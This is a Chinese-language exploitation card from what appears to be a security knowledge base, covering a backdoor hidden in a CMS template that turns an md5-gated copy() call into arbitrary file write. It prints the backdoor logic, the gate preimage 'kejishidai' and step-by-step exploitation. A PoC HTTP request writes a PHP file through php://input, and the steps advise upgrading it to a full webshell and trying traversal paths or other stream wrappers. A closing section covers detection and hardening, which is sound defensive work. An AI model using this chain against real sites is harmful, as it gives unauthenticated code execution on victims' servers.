---
id: web-php-rce-md5-gated-copy-php-input-backdoor
title: CMS 源码内置 copy 后门：session 参数 md5 门禁 + url=php://input 把 POST 体写入任意文件
type: scenario
domain: web
path: web/php/rce
technique: php-md5-gated-copy-php-input-backdoor
tags:
- php
- backdoor
- code-audit
- copy
- php-input
- md5
- arbitrary-file-write
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V868
  verified_at: '2026-11-16T18:15:17+08:00'
  notes: 已对照原文与21图核对：原文明确 md5(session)==9c224bc6b59179729b15e1dddcbb5c82 且执行 copy(trim($_GET[url]),$_GET[cms])；本机计算 md5('kejishidai')=9c224bc6b59179729b15e1dddcbb5c82，与原像一致；图11 POST /app/templates/m/content_list.php?session=kejishidai&url=php://input&cms=test.p... 返回200，图12 /app/templates/m/test.php 输出 phpinfo，copy(php://input) 写马链打通。说明：原文 img/10.png 与 img/15.png 为同一张截图（均显示 $page['get']=$_GET;，MD5相同），后门代码本体仅以正文文字给出，未影响卡内结论。dedup 候选 phpstudy/muyucms 等均非同链；原文未给 CMS 版本，affected_versions 留空正确。未验证点：未在本机复跑后门写入（依赖该 CMS 源码）。
url: /docs/web/php/rce/web-php-rce-md5-gated-copy-php-input-backdoor/
draft: false
kb_aliases:
- copy 隐藏后门
- session md5 门禁
- php://input 写文件
- copy(trim($_GET[url]),$_GET[cms])
- 源码后门审计
- 模板文件内置后门
---

## 一句话结论

部分开源 CMS 的模板文件里藏着源码级后门：当 `md5($_GET['session'])` 等于写死的 `9c224bc6b59179729b15e1dddcbb5c82` 时，执行 `copy(trim($_GET['url']), $_GET['cms'])`；攻击者只要从源码/泄露备份中读到该门禁值，提交 `?session=kejishidai&url=php://input&cms=test.php` 并把 WebShell 放在 POST body，`copy` 就会把 `php://input` 流写入当前目录的 `test.php`，访问即执行——不需要任何登录或上传功能。

## 原理

- **`copy()` 支持 PHP 流包装器**：`copy($src, $dst)` 的源可以是 `php://input`，它代表原始 POST body 的可读流；`copy` 会把流内容原样写入目标文件。目标 `$_GET['cms']` 由请求控制，相对路径落在脚本所在目录（本例 `/app/templates/m/`），因此可以直接落 `test.php`。
- **md5 门禁让后门“不显眼”**：代码先判断 `md5($_GET['session']) == '9c224bc6b59179729b15e1dddcbb5c82'`，只有知道原像（`kejishidai`）的请求才进入后门分支；普通访问、扫描器、甚至大多数审计工具只看到一段普通的参数判断，不会触发写文件。该 md5 值可由请求参数 `session=kejishidai` 直接命中。
- **后门与业务代码混在一起**：后门位于模板文件 `content_list.php` 中，不是独立 shell 文件；它随正常模板一起部署，文件完整性基线也容易把它当合法代码。攻击面来自“源码可读”——开源 CMS、源码泄露、备份包、LFI 读源码等都能获得门禁值。
- **为什么危害是完整的**：`copy` 的源和目标都可控，写文件不需要上传点、不需要数据库、不需要后台；写入的 PHP 文件由 Web 容器解析，直接得到命令执行。若目标目录不可写，可把 `cms` 设为其他可写路径（相对路径穿越或多级目录）。
- **与正常功能的区别**：这不是业务设计的“文件复制”功能，而是预留的隐蔽入口；门禁值写死在代码里、参数名与业务无关（`session`/`url`/`cms`），审计时应重点看 `copy`/`file_put_contents` 等写文件函数与请求参数、md5 比较的组合。

## 触发条件

- 目标部署的 CMS/应用源码包含该后门（本例为某开源 CMS v2.0 的 `/templates/m/content_list.php`）。
- 攻击者能读到源码或已知门禁值（开源仓库、泄露备份、LFI/任意文件读取、源码包等）。
- Web 进程对目标目录有写权限，且写入的扩展名会被 PHP 解析。
- `php://input` 未被禁用（默认可用）。

## 利用步骤

1. 源码审计：搜索 `copy(`、`file_put_contents`、`fwrite` 等写文件函数，检查参数是否来自 `$_GET`/`$_POST`；同时搜索 `md5(` 比较、`===` 硬编码哈希、`php://input` 等特征。
2. 定位后门：本例 `/templates/m/content_list.php` 中判断 `md5($_GET['session']) == '9c224bc6b59179729b15e1dddcbb5c82'`，命中后执行 `copy(trim($_GET['url']), $_GET['cms'])`。
3. 还原门禁原像：对候选字符串做 md5 或直接使用已知值；本例 `md5('kejishidai')` 正好等于该哈希，因此 `session=kejishidai`。
4. 构造写文件请求：`session=kejishidai`、`url=php://input`、`cms=test.php`，POST body 放 `<?php phpinfo();?>`。
5. 访问 `/app/templates/m/test.php` 验证执行；确认后替换为功能完整的一句话/管理马，并清理测试文件。
6. 若当前目录不可写，把 `cms` 改为 `../../可写目录/x.php` 或绝对路径尝试；若 `php://input` 被过滤，可换 `data://`、`php://filter` 等流（取决于 `allow_url_fopen` 配置）。

## PoC

```http
POST /app/templates/m/content_list.php?session=kejishidai&url=php://input&cms=test.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 18

<?php phpinfo();?>
```

```text
# 响应 200 后访问：
GET /app/templates/m/test.php
# 返回 phpinfo，说明 copy(php://input, test.php) 写入并执行成功
```

```text
# 门禁值验证
md5('kejishidai') = 9c224bc6b59179729b15e1dddcbb5c82
```

## 变体与关联

- **变体（门的形态）**：门禁可换成其他哈希、固定 token、Cookie/Header 校验；写文件函数可换成 `file_put_contents`、`fwrite`、`fopen(...,'w')`、`move_uploaded_file`。
- **变体（源的形态）**：`url` 还可为远程 HTTP 地址（`allow_url_fopen=On` 时 `copy` 直接拉取）、`data://`、`php://filter`；目标可写任意路径。
- **变体（隐藏位置）**：后门可放在模板、语言包、插件、正常业务文件尾部，甚至用注释/条件包裹，降低被 grep 直接发现的概率。
- **关联**：[[web-php-rce-header-gated-backdoor-call-user-func]]（请求头门禁 + call_user_func 的另一种隐蔽后门形态）、[[ctf-web-awd-webshell-md5-ua-ip-reuse-gate]]（md5 门禁的 WebShell 复用防护）、[[web-php-rce-bt-waf-copy-remote-godzilla-encoded-shell]]（`copy` 远程拉马的同类写文件原语）、[[web-php-file-inclusion-filter-chain-exec-write-webshell]]（PHP 流写法落 shell）。

## 检测与防御

- **源码审计**：重点 grep `copy(`、`file_put_contents(`、`fwrite(`、`fopen(` 的源/目标是否来自 `$_GET`/`$_POST`/`$_REQUEST`；同时搜索 `md5($_` 与硬编码哈希、`php://input`、`trim($_GET` 等组合特征；对第三方 CMS 源码做供应链审查。
- **部署加固**：不使用带后门的旧版本源码；升级到官方修复版本或移除后门代码；Web 目录只读或对写操作审计。
- **运行时检测**：监控 Web 进程创建新 `.php` 文件（尤其模板目录）、`copy`/`file_put_contents` 从 `php://input`/远程 URL 写入脚本；文件完整性监控（inotify/EDR）与 YARA 规则扫描 `copy(trim($_GET` 类特征。
- **权限**：Web 进程最小权限，模板目录不可写；`allow_url_fopen` 按需关闭；对 `php://input` 写文件的行为做审计告警。
- **响应**：确认后门后立即删除/隔离文件、排查同批源码与其他站点是否部署同一版本、轮换数据库与后台凭据。
